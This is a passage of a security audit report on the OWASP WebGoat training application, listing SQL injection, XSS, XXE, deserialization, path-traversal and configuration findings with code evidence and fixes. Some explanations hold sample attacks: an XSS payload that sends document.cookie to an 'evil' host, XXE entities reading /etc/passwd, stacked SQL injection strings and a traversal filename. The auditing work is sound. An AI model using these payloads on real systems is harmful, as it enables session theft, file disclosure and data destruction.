- **Explanation**: The raw database error text is embedded into the HTML response body with no encoding. The driver's error message commonly echoes the offending SQL fragment, which contains attacker-controlled `name`/`auth_tan` values, so a payload such as `name='</span><script>/*...*/</script>` (or an invalid-input error that reflects the term) is rendered as executable markup in the victim's browser. This yields reflected XSS: session/lesson-token theft, and, because the endpoint is a same-origin `POST`, forgery of further lesson requests. The same pattern is repeated at line 95 for the generic `Exception` handler.

### [MEDIUM] Reflected/stored XSS: database values and column names written into HTML without encoding
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
        for (int i = 1; i < (numColumns + 1); i++) {
          table.append("<th>" + resultsMetaData.getColumnName(i) + "</th>");
        }
        table.append("</tr>");

        results.beforeFirst();
        while (results.next()) {
          table.append("<tr>");
          for (int i = 1; i < (numColumns + 1); i++) {
            table.append("<td>" + results.getString(i) + "</td>");
          }
```
- **Explanation**: Every column value (and column name) retrieved from the result set is concatenated straight into the `<table>` HTML that is returned to the browser and never HTML-escaped. Because the query is attacker-influenced (see the SQL injection above) and because the same database is writable by other application features/injection lessons, any attacker-supplied string containing `<img src=x onerror=...>` stored in the `employees` table is executed in every victim's session that views this lesson — a stored XSS in the table rendering path. Output should be HTML-encoded (or the table built with an escaping-aware template).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:51`
- **CWE**: CWE-89
- **Evidence**:
```java
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
      ...
      Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
      SqlInjectionLesson8.log(connection, queryInjection);
      statement.execute(queryInjection);
```
- **Explanation**: Both `name` and `auth_tan` come directly from user-controlled `@RequestParam` values (line 44) and are concatenated into the SQL string without any escaping, parameterization, or validation, then executed with `Statement.execute()`. An attacker can close the quoted literal and inject arbitrary SQL. Because HSQLDB accepts multiple semicolon‑separated statements in a single `Statement.execute()` call and the connection is put into an explicit transaction that is **committed** on the success path (line 72), the injection is not limited to `SELECT`: payloads such as `x' OR '1'='1` bypass the auth check, and stacked statements (`'; UPDATE employees SET salary=999999 WHERE ...; --`) permanently modify the data set, and `DROP TABLE`/`CREATE TABLE` payloads can destroy or alter the schema. Since the driver is used with `CONCUR_UPDATABLE` and full DDL/DML rights, this gives an unauthenticated-with-lesson-account attacker full read/write control of the backing database (and, on servers where the same JDBC URL pattern is used against other databases, a path to credential/data exfiltration and in some configurations OS-level impact). Fix: use a `PreparedStatement` with bound parameters (and validate `name`/`auth_tan` types).

### [MEDIUM] Reflected XSS through unescaped SQLException message in lesson output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The raw `SQLException` message is concatenated into an HTML fragment that is returned to the browser as the lesson `output` (which the WebGoat front end renders as HTML, not text). HSQLDB's error text for malformed SQL includes the offending statement (e.g. `syntax error ... in SELECT * FROM employees WHERE last_name = '<payload>' ...`), and that statement contains the attacker-supplied `name`/`auth_tan` values verbatim. A request such as `name=<img src=x onerror=...>` triggers a parse/SQL error whose message reflects the payload, giving script execution in the victim's browser session (session/CSRF-token theft, and, combined with the same-origin WebGoat endpoints, further exploitation). The same unescaped-output pattern is also reachable from the success/failure paths because `SqlInjectionLesson8.generateTable(...)` renders database rows — which the injection above can be used to write attacker-controlled HTML into. Fix: HTML-encode (`HtmlUtils.htmlEscape`) any error/data content placed into `output`, or return structured data and let the client escape it.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Unsafe deserialization of user-controlled XML with XStream (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:26`
- **CWE**: CWE-502
- **Evidence**:
```java
  @PostMapping("/VulnerableComponents/attack1")
  public @ResponseBody AttackResult completed(@RequestParam String payload) {
    XStream xstream = new XStream();
    xstream.setClassLoader(Contact.class.getClassLoader());
    xstream.alias("contact", ContactImpl.class);
    xstream.ignoreUnknownElements();
    Contact contact = null;

    try {
      if (!StringUtils.isEmpty(payload)) {
        payload =
            payload
                .replace("+", "")
                .replace("\r", "")
                .replace("\n", "")
                .replace("> ", ">")
                .replace(" <", "<");
      }
      contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter (attacker-controlled, unauthenticated POST to `/VulnerableComponents/attack1`) is fed directly into `XStream.fromXML()`. The `XStream` instance is created with no security framework configured — no `XStream.addPermission(...)`/`allowTypes(...)`/`XStream.setupDefaultSecurity(...)` allow-list — and `setClassLoader(Contact.class.getClassLoader())` does not restrict which types may be instantiated (it only selects where classes are loaded from). `ignoreUnknownElements()` does not stop exploitation because the attacker simply targets aliased/convertible types. An attacker can submit a crafted `<dynamic-proxy>` / `<map>` / `Comparable[]` gadget (the classic CVE-2013-7285-style `EventHandler` + `Runtime` chain, or newer XStream CVE gadgets) that instantiates arbitrary classes and invokes setters/converters during unmarshalling, leading to arbitrary code execution on the server with the privileges of the WebGoat process (file read/write, outbound connections, credential theft). The string "sanitization" above only strips whitespace/`+` characters, which does nothing to neutralize type-based gadgets. The subsequent `contact.getFirstName()` call even deliberately triggers the getter, which is the sink in the proxy/`toString`-based exploit chains. In addition, the caught exception message is echoed back to the caller (`output(ex.getMessage())`), giving the attacker error-based feedback that accelerates gadget discovery.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized `field1` in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
      userSessionData.setValue("xss-reflected1-complete", "false");
      StringBuilder cart = new StringBuilder();
      cart.append("Thank you for shopping at WebGoat. <br />Your support is appreciated<hr />");
      cart.append("<p>We have charged credit card:" + field1 + "<br />");
      cart.append("                             ------------------- <br />");
      cart.append("                               $" + totalSale);
```
```
      if (XSS_PATTERN.test(field1)) {
        userSessionData.setValue("xss-reflected-5a-complete", "true");
        if (field1.toLowerCase().contains("console.log")) {
          return success(this)
              .feedback("xss-reflected-5a-success-console")
              .output(cart.toString())
              .build();
        } else {
          return success(this)
              .feedback("xss-reflected-5a-success-alert")
              .output(cart.toString())
              .build();
        }
      } else {
        userSessionData.setValue("xss-reflected1-complete", "false");
        return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
      }
```
- **Explanation**: The `field1` request parameter (line 49) is concatenated verbatim into the `cart` HTML string with no HTML/URL encoding or context-aware escaping, and that string is handed to the client as the assignment `output`, which is rendered into the lesson page. Every response path (success and failure — see `output(cart.toString())` at lines 79, 84 and 89) reflects the attacker-controlled value, so any payload is executed in the victim's browser: e.g. `?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<img src=x onerror=fetch('//evil/'+document.cookie)>&field2=x`. The `XSS_PATTERN` regex is not a defense — it is only used to decide whether the exercise is marked "complete"; it never filters or encodes the value, and it is trivially bypassed by any vector not matching the literal `<script>(console.log|alert)(...)</script>` form (event handlers, `<svg onload=...>`, `<iframe src=javascript:...>`, etc.). Impact: full script execution in the victim's session origin — theft of session cookies/JWT, credential and CSRF-token harvesting, DOM defacement, and actions performed as the logged-in user (including manipulating the WebGoat assignment state, since the attacker-supplied payload can issue authenticated requests to the assignment endpoints). Because the sink is a `GET` endpoint with query-string parameters, the payload can be delivered as a single crafted link. The fix is context-appropriate output encoding (e.g. HTML-escape `field1`, or build the response through a template engine with auto-escaping) rather than pattern-based checks.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

## Findings

### [MEDIUM] Unsanitized attacker-controlled XML passed to shared parser (XXE sink)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
    @PostMapping(path = "/xxe/blind", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
    @ResponseBody
    public AttackResult addComment(
        @RequestBody String commentStr, @AuthenticationPrincipal WebGoatUser user) {
      ...
      try {
        Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint binds the entire HTTP request body (any content type — `consumes = ALL_VALUE`) as a raw string and hands it straight to `CommentsCache.parseXml(...)` without any local hardening: no XXE-safe `DocumentBuilderFactory`/`XMLInputFactory` configuration, no DTD/external-entity disabling, no input validation. Whether external entity resolution actually happens is decided inside `CommentsCache`, not here, and this is the *blind* XXE lesson — for a blind exfiltration to be possible the parser has to be able to resolve external (parameter) entities and issue outbound requests. If that is the case (as the lesson design implies), any authenticated user can POST a DOCTYPE/`SYSTEM` or parameter-entity payload (or an OOB payload pointing at WebWolf/a DTD the attacker controls) and read `file:///…` content or force the server to issue requests to internal hosts (SSRF into cloud/container metadata endpoints). The endpoint provides no defense-in-depth: mitigation is entirely delegated to a shared component that is not audited here. Fix by disabling DTDs and external entities (`FEATURE_SECURE_PROCESSING`, `disallow-doctype-decl`, `external-general-entities=false`, `IS_SUPPORTING_EXTERNAL_ENTITIES=false`) at the parse site and validating the XML against a schema.

### [LOW] Assignment "success" condition always true when the secret is empty (incorrect comparison / logic bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:71`
- **CWE**: CWE-697
- **Evidence**:
```
    var fileContentsForUser = userToFileContents.getOrDefault(user, "");

    // Solution is posted by the user as a separate comment
    if (commentStr.contains(fileContentsForUser)) {
      return success(this).build();
    }
```
- **Explanation**: `getOrDefault(user, "")` yields an empty string whenever no secret has been generated for the principal (lesson never initialized/visited, `initialize()` removed the entry, or a `null` `@AuthenticationPrincipal`). `commentStr.contains("")` — and `"".contains(comment.getText())` at line 80 — is unconditionally `true`, so the very first `POST /xxe/blind` (even with an empty body) is rewarded with `success(this).build()` and the assignment is marked solved with no exploitation at all, and every legitimate comment is silently rewritten to `"Nice try, you need to send the file to WebWolf"`. The empty sentinel must be rejected explicitly (e.g. return an error/failed state when no secret exists) instead of being used as a match value.

### [LOW] Raw parser exception text reflected to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:85`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (Exception e) {
        return failed(this).output(e.toString()).build();
      }
```
- **Explanation**: `e.toString()` of an XML/SAX exception is returned verbatim in the JSON response. XML parser errors routinely contain absolute filesystem paths, resolver/URI fragments and internal class names (e.g. `file:/opt/webgoat/...`, `com.sun.org.apache.xerces...`), which gives an attacker the path layout needed to craft XXE/SSRF payloads and confirms whether a given entity/URL resolved — a usable error-based oracle for a *blind* injection point. Exception details should be logged server-side and a generic message returned.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

## Findings

### [HIGH] XML External Entity (XXE) injection in `parseXml`
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: Attacker-supplied XML (the body of a posted comment) is parsed with a freshly created `XMLInputFactory` whose safe defaults are *not* applied unless the caller passes `securityEnabled == true`. The parser is created before any hardening and no DTD/entity restrictions are set in the insecure path, so a payload such as

  ```xml
  <?xml version="1.0"?>
  <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
  <comment><from>&xxe;</from><comment>x</comment></comment>
  ```

  causes the parser to resolve an external entity. Because the resulting `Comment` object is stored in the cache and rendered back in the lesson UI, the file contents (or, with an `http://` / `netdoc://` URL, an SSRF request to internal metadata services and intranet hosts) are returned to the attacker. Even in the "hardened" branch the protection relies solely on `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA`; `XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES` and `XMLInputFactory.SUPPORT_DTD` are never set to `false`, so parser behaviour depends entirely on the JAXP implementation on the classpath. If the `securityEnabled` flag originates from a request parameter or any client-influenced value, the attacker can simply turn off the protections and the issue becomes remotely exploitable with no privileges beyond being able to post a comment.

---

### [LOW] Cross-user state modification in `reset`
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:97`
- **CWE**: CWE-285
- **Evidence**:
```java
  public void reset(WebGoatUser user) {
    comments.clear();
    userComments.remove(user);
    initDefaultComments();
  }
```
- **Explanation**: `comments` is a static, process-wide list holding the comments that are visible to *all* users (`visibleForAllUsers == true`). `reset()` accepts a single `WebGoatUser` but unconditionally wipes that shared collection and re-seeds the default entries. Any user who can trigger this method therefore destroys/rewrites the global comment list seen by every other user of the application (data integrity / availability impact for other tenants), instead of only resetting the calling user's own private comments. Additionally, `comments` and `userComments` are plain `ArrayList`/`HashMap` statics mutated from concurrent request threads of a singleton Spring bean, so concurrent add/reset operations can corrupt the map state and cause lost or duplicated entries.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [CRITICAL] XML External Entity (XXE) in user-supplied XML request body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58`
- **CWE**: CWE-611
- **Evidence**:
```java
    if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
        try {
          Comment comment = comments.parseXml(commentStr, false);
          comments.addComment(comment, user, false);
          if (checkSolution(comment)) {
            attackResult = success(this).build();
          }
```
- **Explanation**: The endpoint takes the raw request body (`@RequestBody String commentStr`) and hands it straight to `comments.parseXml(...)` whenever the client-controlled `Content-Type` header merely *contains* `application/xml`. The content of the header is fully attacker-controlled and has no bearing on how the payload is actually parsed, so any authenticated user can post an XML document containing an external entity declaration, e.g.

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

The parser resolves the entity, the resulting comment is stored and echoed back in the assignment response, letting the attacker read arbitrary files reachable by the JVM (source code, `/etc/passwd`, credentials/keystores, cloud metadata files), scan internal hosts/services (`http://169.254.169.254/...`, intranet endpoints) via `SYSTEM`/`ENTITY` URLs (SSRF), and perform blind exfiltration or DoS through nested/billion-laughs style entities. The lesson's own `checkSolution()` confirming the presence of OS directory names in `comment.getText()` demonstrates that entity-resolved file content is returned to the caller.

### [MEDIUM] Full stack trace returned to the client (Information Exposure Through Error Output)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:65`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        String error = ExceptionUtils.getStackTrace(e);
        attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
      }
```
- **Explanation**: `ExceptionUtils.getStackTrace(e)` serializes the complete Java stack trace (class names, library and framework versions, internal package layout, parser/IO error messages and sometimes fragments of the offending document) and writes it into the HTTP response body via `output(error)`. Because the XML/JSON parsing path is driven entirely by attacker-controlled input, an attacker can trivially trigger exceptions and harvest this internal detail. The leaked classpath and library versions make it straightforward to pick matching exploits for known CVEs, and combined with the XXE above it confirms which parser features (DTD/entity resolution, file/HTTP protocols) are enabled.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in user-supplied XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
    public AttackResult createNewComment(
        @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
      String error = "";
      try {
        var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The `/xxe/simple` endpoint takes the raw request body (an arbitrary, attacker-controlled XML document — note `consumes = ALL_VALUE`) and hands it straight to `comments.parseXml(...)`. The whole design of the lesson confirms that external entity resolution is enabled: `checkSolution` (line 72) treats the *content of a local file* being echoed back into the parsed comment text as the "success" condition, and `getSampleDTDFile()` (lines 83‑88) hands the user a DTD containing `<!ENTITY % file SYSTEM "file:.../secret.txt">` plus a parameter entity that exfiltrates `%file;` to an HTTP URL. An attacker therefore can submit XML with inline `SYSTEM "file://..."` entities to read arbitrary files readable by the server process (config files, keys, secrets), use `SYSTEM "http://..."`/gopher-style URIs for SSRF against internal services and cloud metadata endpoints, and in parsers that allow it achieve denial of service via entity-expansion/billion-laughs style payloads. Impact: confidential data disclosure and internal network pivoting.

### [MEDIUM] Stack trace disclosed to the client in assignment response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: Any exception raised while parsing/validating the attacker-supplied XML is fully serialized (`ExceptionUtils.getStackTrace`) and returned verbatim in the JSON response body. An attacker can trivially trigger errors by sending malformed XML or XML with external entity references and harvest internal class names, package layout, parser implementation/version details, file paths of the WebGoat temp directory, and the DTD/URI resolution behavior. This information greatly reduces the effort required to build targeted XXE/SSRF payloads and discloses other internal implementation details that should not be exposed to unauthenticated/low-privileged users.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal / arbitrary file write via unsanitized multipart filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
      var destinationDir = new File(fileLocation, username);
      destinationDir.mkdirs();
      // DO NOT use multipartFile.transferTo(), see
      // https://stackoverflow.com/questions/60336929/java-nio-file-nosuchfileexception-when-file-transferto-is-called
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: `MultipartFile.getOriginalFilename()` returns the raw, client-supplied value from the `Content-Disposition; filename="..."` part header and is never normalized or validated (no `Paths.get(name).getFileName()`, no `normalize()`, no containment check against `destinationDir`). An authenticated attacker can send a request such as:

```
Content-Disposition: form-data; name="file"; filename="../../../../tmp/pwned.sh"
```

`Path.resolve()` happily follows `..` segments (and an absolute filename such as `/tmp/pwned.sh` replaces the base directory entirely), so `Files.copy(is, destinationFile)` writes the attacker-controlled bytes anywhere the JVM user can write. Because `Files.deleteIfExists()` is called first, existing files are also silently overwritten. Impact: writing cron/SSH files (`~/.ssh/authorized_keys`), dropping web shells/JSPs or overwriting application/JAR/config files, tampering with other users' upload directories, or destroying data — all leading to integrity loss and potentially remote code execution. Additionally, since the served path is built with `String.format("files/%s/%s", username, file.getName())`, escaping the intended directory can also cause files to be exposed or clobbered outside the per-user sandbox.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] CSRF protection globally disabled on state-changing endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: The filter chain turns off Spring Security's `CsrfFilter` for the whole application while still using cookie/session-based authentication (`JSESSIONID`-style `WEBWOLFSESSION` cookie, form login, OAuth2 login). Every state-changing request (login, logout, upload via `POST /files`, `POST /requests`, password reset flows) is therefore forgeable: an attacker hosts a page that silently submits a form/auto-submitting POST to any WebWolf endpoint, and a victim's browser attaches the session cookie automatically. Because unauthenticated POSTs to `/files` and `/requests` are also permitted (line 44), an attacker can additionally plant data in a victim's session or, if the victim is logged in, perform any action the victim can perform (e.g. consuming/altering captured credentials, password reset tokens). There is no `SameSite`-based or token-based mitigation configured anywhere in this chain, so the risk is exploitable from any origin the victim can be lured to (this is exactly the classic WebWolf CSRF lesson, but the config as written removes the only defense).

### [MEDIUM] Plaintext password comparison via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: Exposing `NoOpPasswordEncoder` as the global `PasswordEncoder` bean makes the `DaoAuthenticationProvider` (wired in `configureGlobal`, line 69-71) compare the submitted password with the stored value byte-for-byte, and forces `UserService` to persist passwords unhashed. Any disclosure of the user store (backup file, DB dump, error page/log, path-traversal read of the H2/data files) immediately yields cleartext credentials for all WebWolf accounts; because WebWolf users frequently reuse their WebGoat/main-application passwords, this also enables credential-reuse takeover of the main app. Additionally, the non-constant-time string comparison of the raw password is trivially observable. A memory-hard/hashing encoder (e.g. `DelegatingPasswordEncoder` with bcrypt/argon2) must be used instead.

### [MEDIUM] Unauthenticated read access to uploaded files
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
```
- **Explanation**: `GET /files/**` is matched before the `anyRequest().authenticated()` rule, so the entire file/attachment namespace served by WebWolf is readable by any anonymous client — no session, login, or ownership check is applied at the URL level. An unauthenticated attacker who learns or guesses/guess-brute-forces an upload identifier (identifiers in these endpoints are path values handed out to the "victim" and often short/enumerable) can download other users' uploaded files and captured payloads without ever authenticating. This is broken access control on a sensitive object-storage endpoint; access to `/files/**` should require an authenticated, resource-owner-scoped check (or at minimum an unguessable, single-use, expiring token validated by the controller).

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Actuator `env` and `configprops` endpoints exposed with full health details
- **File**: `src/main/resources/application-webgoat.properties:80`
- **CWE**: CWE-200
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The application publishes the Spring Boot `env` and `configprops` endpoints over HTTP in addition to `health`, and configures health to always show full details. Anyone able to reach `/actuator/env`, `/actuator/configprops` and `/actuator/health` retrieves the effective configuration of the application: datasource URL and embedded HSQLDB file location, keystore path/alias, OAuth2 client registration names, bind address/port, classpath and internal directory layout (`webgoat.server.directory`, `webgoat.user.directory`), plus database component health (version, validation query results). This is a large reconnaissance win — it discloses exactly where the persistent datastore and user files live and what credentials-bearing properties exist, which can then be chained with the hard-coded keystore password below or with file-read/path-traversal flaws in other lessons. Even when Spring Boot masks keys matching `password`/`secret`, everything else (paths, hosts, ports, class names, DB state) is disclosed verbatim.

### [MEDIUM] Hard-coded keystore password default
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-type=${WEBGOAT_KEYSTORE_TYPE:PKCS12}
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
server.ssl.key-alias=${WEBGOAT_KEY_ALIAS:goat}
```
- **Explanation**: The TLS private-key store ships inside the application artifact with a well-known default password (`password`). Any attacker who obtains the packaged JAR (or the `goatkeystore.pkcs12` entry from the classpath) can run `pkcs12`/`keytool` and extract the private key of the `goat` alias, since the only secret protecting it is a publicly documented constant. That enables decryption of captured TLS traffic (when SSL is enabled) and impersonation of the server in man-in-the-middle position. Because the value is a *default* for an environment variable, most deployments will silently keep this password.

### [MEDIUM] Verbose stack traces returned to clients (`include-stacktrace=always`)
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Every unhandled exception is rendered with the full server-side stack trace and exception message to the remote client. Attackers use this to enumerate internal class/package names, framework and library versions, SQL/HQL fragments, file paths and the code path that failed — turning generic 500 errors into a reliable oracle for building targeted exploits (e.g. confirming injection points, discovering the lesson/DAO classes behind an endpoint).

### [MEDIUM] Cleartext HTTP transport for the application, advertised URL and OAuth flow
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
```
webgoat.url=http://${webgoat.host}:${server.port}${server.servlet.context-path}
...
webwolf.url=http://${webwolf.host}:${webwolf.port}${webwolf.context}
```
- **Explanation**: TLS is disabled by default and the URLs the application generates/advertises for itself and for WebWolf are plain `http://`. All traffic — login credentials, session cookies, lesson data, and the OAuth2 client registration callbacks — travels in clear text. Anyone on the network path (or any malicious actor able to observe/unsecure the container network) can sniff session identifiers and credentials and hijack authenticated sessions. Combined with the hard-coded keystore password above, the TLS option that does exist provides no real protection either.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
function login(user) {
    $.ajax({
        type: 'POST',
        url: 'JWT/refresh/login',
        contentType: "application/json",
        data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
    }).success(
```
- **Explanation**: The username (`Jerry`, line 2) and the password `bm5nhSkxCXZkKRy4` are shipped to every browser as part of the page's JavaScript. Anyone who views the page source or issues `curl` against the script retrieves valid credentials and can authenticate against `JWT/refresh/login`, obtaining a legitimate `access_token` and `refresh_token` for that account. Because these tokens are long-lived and the refresh flow is exposed (`JWT/refresh/newToken`), the attacker gains persistent access as the embedded user, and any other client that reuses this static secret is compromised identically. Secrets must never be embedded in client code; authentication data should come from a user at runtime and be stored/verified server-side.

### [MEDIUM] JWT access and refresh tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```
        function (response) {
            localStorage.setItem('access_token', response['access_token']);
            localStorage.setItem('refresh_token', response['refresh_token']);
        }
```
- **Explanation**: Both the access token and the (long-lived) refresh token are persisted in `localStorage`, which is readable by any script executing on the origin (`localStorage.getItem(...)`). `localStorage` is not protected by `HttpOnly`, `Secure`, or `SameSite` semantics, so any XSS, injected third-party script, malicious browser extension, or any injected `webgoat.customjs` callback on the page can exfiltrate both tokens with a single `fetch`/`XMLHttpRequest` call to an attacker-controlled host. Possession of the refresh token then allows the attacker to mint fresh access tokens via the `JWT/refresh/newToken` endpoint even after the original session ends, giving full and persistent account takeover. Tokens should be kept in `HttpOnly`/`Secure`/`SameSite=Strict` cookies (with CSRF protection) rather than in web storage.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

## Findings

### [HIGH] DOM-based XSS – unescaped server response injected with jQuery `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```js
                renderFeedback: function (feedback) {
                    var s = this.removeSlashesFromJSON(feedback);
                    this.$curFeedback.html(polyglot.t(s) || "");
                    this.$curFeedback.show(400)

                },
```
- **Explanation**: `feedback` is the raw JSON field returned by the attack endpoint (`data.feedback`) and is written straight into the DOM with `.html()`, which parses any markup it contains. Any HTML/`<script>`/event-handler payload that the server echoes back in the feedback (e.g. reflected input echoed by the server, an injected `onerror`/`<img>`/`<svg>` payload, or a malicious value stored by another user and later rendered) is executed in the victim's WebGoat session. This yields session-cookie/token theft, CSRF-state hijacking and arbitrary same-origin requests. Note also that `removeSlashesFromJSON()` strips backslash escapes from the payload, actively defeating any backslash-based escaping the server may have applied before the value reaches this sink.

### [HIGH] DOM-based XSS – unescaped attack output rendered with jQuery `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:180`
- **CWE**: CWE-79
- **Evidence**:
```js
                renderOutput: function (output) {
                    var s = this.removeSlashesFromJSON(output);
                    this.$curOutput.html(polyglot.t(s) || "");
                    this.$curOutput.show(400)
                },
```
- **Explanation**: `data.output` (line 121: `this.renderOutput(data.output || "")`) is server-controlled data that, for many assignments, contains user-supplied request data echoed back by the vulnerable endpoint. Because it is inserted with `.html()` rather than `.text()`, a payload such as `<img src=x onerror=/*...*/>` embedded in the reflected output executes JavaScript in the page origin. `polyglot.t()` performs no HTML-escaping (it only does `%{}` interpolation), so it provides no protection. Impact: script execution in the authenticated user's session, form/credential capture, and forced state-changing requests.

### [MEDIUM] DOM-based XSS in `showTestParam` (unsanitized parameter concatenated into HTML)
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```js
                showTestParam: function (param) {
                    this.$el.find('.lesson-content').html('test:' + param);
                },
```
